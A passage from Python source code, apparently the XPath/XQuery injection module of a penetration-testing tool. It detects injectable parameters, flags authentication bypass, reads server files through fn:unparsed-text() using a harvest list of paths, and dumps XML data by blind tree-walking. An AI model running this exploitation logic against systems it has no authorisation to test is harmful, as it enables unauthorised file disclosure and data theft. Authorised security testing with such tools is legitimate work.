                    logger.info("%s parameter '%s' is vulnerable to XPath injection (back-end: '%s')" % (place, parameter, backend))
                    slots.append(Slot(place=place, parameter=parameter, backend=backend,
                                      oracle=oracle, template=oracle.template, payload=payload,
                                      boundary=boundary))
                    continue

                # Detection-only: boolean differentiation confirmed but no extraction boundary.
                # Report as auth bypass on credential fields; log generically otherwise.
                found += 1
                if _isPasswordParam(parameter):
                    title = "XPath auth bypass"
                    logger.info("%s parameter '%s' allows XPath authentication bypass (true and false conditions produce different responses)" % (place, parameter))
                else:
                    title = "XPath boolean-based blind (detection-only)"
                    logger.info("%s parameter '%s' is vulnerable to XPath injection (detection-only, back-end: '%s')" % (place, parameter, backendHint or "Generic XPath"))
                if conf.beep:
                    beep()
                conf.dumper.singleString("---\nParameter: %s (%s)\n    Type: XPath injection\n    Title: %s\n    Payload: %s=%s\n---" % (parameter, place, title, parameter, payload))
                continue

            if backendHint:
                logger.info("%s parameter '%s' reaches an XPath parser (back-end: '%s'), but no exploitable boolean-based blind injection could be established" % (place, parameter, backendHint))

    if not slots:
        if found:
            logger.info("XPath injection confirmed, but data cannot be extracted through it")
            logger.info("XPath scan complete")
            return
        if tested:
            warnMsg = "no parameter appears to be injectable via XPath injection (%d tested)" % tested
        else:
            warnMsg = "no parameters found to test for XPath injection"
        logger.warning(warnMsg)
        return

    # Select the first oracle-bearing slot with an extractable boundary for tree-walking
    slot = next((_ for _ in slots if _.oracle and _.boundary and _.boundary.extractable), None)
    if not slot:
        logger.info("XPath scan complete")
        return

    original = _originalValue(slot.place, slot.parameter) or "x"
    # SAME base the oracle was calibrated with (see _extractionBase / _makeOracle)
    base = _extractionBase(original, slot.boundary)
    builder = _XPathPayloadBuilder(base, slot.boundary)
    oracle = slot.oracle

    # Refine backend fingerprint if generic
    if not slot.backend or slot.backend == "Generic XPath":
        backend = _backendFromError(oracle.template)
        if backend:
            backend = _fingerprintByError(backend)
            if backend:
                logger.info("identified back-end: '%s'" % backend)
                slot = slot._replace(backend=backend)

    # An XQuery/XPath-2.0+ processor accepts the same boundary but a far larger language, so say so and
    # use it: fn:unparsed-text() turns the proven boolean oracle into a file-read primitive.
    isXQuery = _probeXQuery(oracle, builder)
    if isXQuery:
        logger.info("the back-end evaluates XQuery / XPath 2.0+ (fn:string-join, fn:matches, fn:unparsed-text are available)")
        if slot.backend in (None, "Generic XPath"):
            slot = slot._replace(backend="Generic XQuery / XPath 2.0+")

    title = "XQuery boolean-based blind" if isXQuery else "XPath boolean-based blind"
    conf.dumper.singleString("---\nParameter: %s (%s)\n    Type: %s injection\n    Title: %s\n    Payload: %s=%s\n---" % (slot.parameter, slot.place, "XQuery" if isXQuery else "XPath", title, slot.parameter, slot.payload))

    if isXQuery:
        # A confirmed XQuery back-end is exploited automatically, like every other non-SQL engine: the
        # tree walk below is the data dump, and fn:unparsed-text() is the file-read impact. An explicit
        # '--file-read' overrides the harvest and is honoured verbatim instead.
        if conf.fileRead:
            logger.info("reading file '%s' through fn:unparsed-text()" % conf.fileRead)
            content = _xqueryFileRead(oracle, builder, conf.fileRead)
            if content:
                logger.info("XQuery file read succeeded (%d characters)" % len(content))
                _dumpFileRead(conf.fileRead, content)
            else:
                logger.warning("XQuery file read of '%s' failed" % conf.fileRead)
        else:
            # Readability is PROVED across the list for about one request per path, then a short
            # prefix is sampled from the first hit. Extracting every file would cost thousands of
            # bisection round-trips - impact is established by reading a file at all, not by volume.
            logger.info("probing which files are readable through fn:unparsed-text()")
            readable = []
            for path in XQUERY_FILE_HARVEST:
                try:
                    if oracle.extract(builder.predicate("string-length(%s)>0" % (XQUERY_FILE_READ % _xpathQuote(path)))):
                        readable.append(path)
                        logger.info("'%s' is readable" % path)
                except InconclusiveError:
                    break
            if readable:
                sample = _xqueryFileRead(oracle, builder, readable[0], quiet=True, maxLen=XQUERY_HARVEST_CHARS)
                if sample:
                    logger.info("read the first %d characters of '%s'" % (len(sample), readable[0]))
                    _dumpFileRead(readable[0], sample)
                conf.dumper.singleString("XQuery: readable through fn:unparsed-text():\n%s"
                                         % "\n".join("  %s" % _ for _ in readable))
                logger.info("use option '--file-read' to retrieve any of these files in full")
            else:
                logger.info("no file could be read automatically through fn:unparsed-text()")
    elif conf.fileRead:
        logger.warning("option '--file-read' requires an XQuery / XPath 2.0+ back-end (this one supports XPath 1.0 only)")

    # Blind XML tree-walking (attempted document-root traversal)
    logger.info("walking XML document tree (depth limit: %d)" % XPATH_MAX_DEPTH)
    root = _walkTree(oracle, builder)

    if root:
        columns, rows = _treeToTable(root)
        logger.info("extracted %d node(s) from XML tree" % (len(rows)))
        _dumpTable("XPath: %s parameter '%s' XML tree" % (slot.place, slot.parameter), columns, rows)
    else:
        warnMsg = "XPath injection is confirmed, but the XML tree could not be walked. "
        warnMsg += "This may indicate a restricted XPath context (subtree, scalar, or predicate-only)"
        logger.warning(warnMsg)

    logger.info("XPath scan complete")
